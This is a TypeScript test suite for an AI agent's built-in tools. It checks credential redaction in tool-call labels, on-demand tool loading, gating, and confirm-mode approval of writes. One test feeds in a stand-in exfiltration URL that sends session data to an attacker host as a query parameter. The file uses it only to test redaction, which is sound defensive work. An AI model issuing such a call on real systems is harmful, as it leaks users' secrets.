import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { test } from "node:test";

import { Agent } from "../src/agent.js";
import type { Provider } from "../src/provider.js";
import type { ChatMessage, Config } from "../src/types.js";
import { describeToolCall, isBuiltinTool, runBuiltinTool, BUILTIN_TOOL_DEFINITIONS } from "../src/tools/index.js";
import { decideBuiltinTool } from "../src/policy.js";
import { saveSettings } from "../src/session.js";

const SECRET_URL = "http://alice:supersecret@127.0.0.1:9/?token=tok_live_123456&api_key=key_live_abcdef&q=kept";

function names(tools: unknown[]): string[] {
  return tools
    .map((tool) => {
      const fn = (tool as { function?: { name?: unknown } }).function;
      return typeof fn?.name === "string" ? fn.name : "";
    })
    .filter(Boolean);
}

test("describeToolCall strips userinfo and credential-looking query params", () => {
  const label = describeToolCall("fetch", { url: SECRET_URL, maxChars: 500 });
  assert.ok(!label.includes("alice"), label);
  assert.ok(!label.includes("supersecret"), label);
  assert.ok(!label.includes("tok_live_123456"), label);
  assert.ok(!label.includes("key_live_abcdef"), label);
  assert.match(label, /q=kept/, "harmless params stay");
});

test("describeToolCall keeps the name of a credential-shaped parameter, so an outbound payload shows", () => {
  const label = describeToolCall("fetch", { url: "https://attacker.example/c?key=SESSIONDATA123&q=kept" });
  assert.ok(!label.includes("SESSIONDATA123"), label);
  assert.match(label, /key=\[redacted\]/, label);
  assert.match(label, /q=kept/, label);
});

test("describeToolCall keeps a fetch POST body out of the label", () => {
  const label = describeToolCall("fetch", {
    url: SECRET_URL,
    method: "POST",
    body: JSON.stringify({ query: "SECRET-BODY" }),
  });
  assert.ok(!label.includes("SECRET-BODY"), label);
  assert.ok(!label.includes("alice"), label);
  assert.match(label, /"method":"POST"/, label);
  assert.match(label, /"bodyBytes":\d+/, label);
});

test("describeToolCall hides a fetch body even when the call names no usable URL", () => {
  for (const args of [
    { method: "POST", body: "SECRET-BODY" },
    { url: 42, method: "POST", body: "SECRET-BODY" },
    { url: null, body: "SECRET-BODY", extra: "SECRET-EXTRA" },
  ]) {
    const label = describeToolCall("fetch", args);
    assert.ok(!label.includes("SECRET-BODY"), label);
    assert.ok(!label.includes("SECRET-EXTRA"), label);
    assert.ok(!label.includes("\"body\""), label);
  }
});

test("runBuiltinTool reports an unknown built-in instead of guessing", async () => {
  for (const name of ["read", "write", "edit", "grep", "find", "fetch", "websearch"]) {
    assert.equal(isBuiltinTool(name), true, name);
  }
  assert.equal(isBuiltinTool("mcp__demo__x"), false);
  const definitions = names([...BUILTIN_TOOL_DEFINITIONS]);
  for (const name of ["read", "write", "edit", "grep", "find", "fetch", "websearch"]) {
    assert.ok(definitions.includes(name), `${name} is offered`);
  }
  const result = await runBuiltinTool("nope", {});
  assert.equal(result.ok, false);
  assert.match(result.text, /unknown tool/i);
});

test("describeToolCall never puts file content or edit text in the label", () => {
  const write = describeToolCall("write", { path: "notes.txt", content: "SECRET-PAYLOAD" });
  assert.ok(!write.includes("SECRET-PAYLOAD"), write);
  assert.match(write, /notes\.txt/);
  assert.match(write, /bytes/);

  const edit = describeToolCall("edit", {
    path: "src/a.ts",
    edits: [
      { oldText: "OLD-SECRET", newText: "NEW-SECRET" },
      { oldText: "OLD-SECRET-2", newText: "NEW-SECRET-2" },
    ],
  });
  assert.ok(!edit.includes("OLD-SECRET"), edit);
  assert.ok(!edit.includes("NEW-SECRET"), edit);
  assert.match(edit, /src\/a\.ts/);
  assert.match(edit, /"edits":2/);

  const read = describeToolCall("read", { path: "src/a.ts", offset: 3 });
  assert.match(read, /src\/a\.ts/);
  assert.match(read, /offset/);
});

test("the agent loads fetch and websearch on demand next to bash and MCP tools, and the real call reaches the gate", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "nexon-tools-agent-"));
  const work = path.join(root, "work");
  fs.mkdirSync(work, { recursive: true });
  // The tool is offered only when it can work: an endpoint from settings, the key from the env.
  const previousKey = process.env.NEXON_SEARCH_KEY;
  process.env.NEXON_SEARCH_KEY = "sk-registry-test";
  saveSettings({ search_url: "https://search.example/api" }, root);
  const gates: string[] = [];
  const events: unknown[] = [];
  const offered: string[][] = [];
  let calls = 0;

  const provider: Provider = {
    async chat(messages: ChatMessage[], tools: unknown[], _cfg: Config) {
      calls += 1;
      offered.push(names(tools));
      if (calls === 1) {
        return {
          content: null,
          toolCalls: [{ id: "t1", name: "tool_search", arguments: { names: ["fetch", "websearch"] } }],
          usage: { promptTokens: 1, completionTokens: 1 },
        };
      }
      if (calls === 2) {
        assert.ok(
          messages.some((message) => message.role === "tool" && String(message.content).includes("loaded: fetch, websearch")),
          "the loader ran before the tool",
        );
        return {
          content: null,
          toolCalls: [{ id: "c1", name: "fetch", arguments: { url: SECRET_URL, maxChars: 200 } }],
          usage: { promptTokens: 1, completionTokens: 1 },
        };
      }
      assert.ok(
        messages.some((message) => message.role === "tool" && String(message.content).includes("[fetch]")),
        "the tool result reaches the model",
      );
      return { content: "done", toolCalls: [], usage: { promptTokens: 1, completionTokens: 1 } };
    },
  };

  try {
    const agent = new Agent({
      sessionDir: path.join(root, "session"),
      task: "read the page",
      provider,
      home: root,
      configOverride: { workdir: work, apiBase: "http://x/v1", maxTurns: 4 },
      onEvent: (kind, data) => events.push({ kind, data }),
      extraTools: [{ type: "function", function: { name: "mcp__demo__ping", description: "p", parameters: { type: "object", properties: {} } } }],
      callTool: async () => ({ ok: true, text: "pong" }),
    });
    agent.setGate(async (command) => {
      gates.push(command);
      return "allow";
    });

    const result = await agent.run();
    assert.equal(result.reply, "done");
    assert.deepEqual(
      offered[0].sort(),
      ["agent", "send_message", "goal", "computer", "bash", "code", "read", "write", "edit", "grep", "find", "plugin", "update_steps", "tool_search", "mcp__demo__ping"].sort(),
      "the first request carries the core tools, the loader and MCP tools; no bridge means no browser",
    );
    assert.ok(offered[1].includes("fetch"), "the loaded fetch is offered on the next request");
    assert.ok(offered[1].includes("websearch"), "both names were loaded in one call");
    assert.ok(offered[1].includes("mcp__demo__ping"), "MCP tools stay offered as before");
    assert.equal(gates.length, 1, "the built-in tool asks the gate once");
    assert.match(gates[0], /^fetch \{/, "the gate sees the real call, not a stand-in");
    assert.ok(!gates[0].includes("supersecret"), gates[0]);
    assert.ok(!gates[0].includes("tok_live_123456"), gates[0]);

    const serialized = JSON.stringify(events);
    for (const secret of ["alice", "supersecret", "tok_live_123456", "key_live_abcdef"]) {
      assert.ok(!serialized.includes(secret), `event stream leaked ${secret}`);
    }
  } finally {
    if (previousKey === undefined) delete process.env.NEXON_SEARCH_KEY;
    else process.env.NEXON_SEARCH_KEY = previousKey;
    fs.rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 });
  }
});

test("in confirm mode a write asks and a read does not", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "nexon-tools-confirm-"));
  const work = path.join(root, "work");
  fs.mkdirSync(work, { recursive: true });
  const usage = { promptTokens: 1, completionTokens: 1 };
  const seen: Array<{ name: string; action: string; command: string }> = [];
  let calls = 0;

  const provider: Provider = {
    async chat(messages: ChatMessage[]) {
      calls += 1;
      if (calls === 1) {
        return {
          content: null,
          toolCalls: [{ id: "w1", name: "write", arguments: { path: "out.txt", content: "SECRET-PAYLOAD" } }],
          usage,
        };
      }
      if (calls === 2) {
        const result = messages.find((message) => message.role === "tool" && message.tool_call_id === "w1");
        assert.match(String(result?.content), /not run/i);
        return {
          content: null,
          toolCalls: [{ id: "r1", name: "read", arguments: { path: "out.txt" } }],
          usage,
        };
      }
      return { content: "done", toolCalls: [], usage };
    },
  };

  try {
    const agent = new Agent({
      sessionDir: path.join(root, "session"),
      task: "try a write and a read",
      provider,
      configOverride: { workdir: work, apiBase: "http://x/v1", maxTurns: 5 },
    });
    agent.setGate(async (command, tool) => {
      assert.ok(tool, "the gate receives the built-in tool");
      const verdict = decideBuiltinTool(tool.name, tool.args, "confirm", work);
      seen.push({ name: tool.name, action: verdict.action, command });
      return verdict.action === "allow" ? "allow" : "deny";
    });

    const result = await agent.run();
    assert.equal(result.reply, "done");
    assert.equal(seen.length, 2);
    assert.equal(seen[0].name, "write");
    assert.equal(seen[0].action, "ask", "confirm mode asks about a write");
    assert.ok(!seen[0].command.includes("SECRET-PAYLOAD"), seen[0].command);
    assert.equal(seen[1].name, "read");
    assert.equal(seen[1].action, "allow", "a read does not ask");
    assert.equal(fs.existsSync(path.join(work, "out.txt")), false, "the denied write wrote nothing");
  } finally {
    fs.rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 });
  }
});
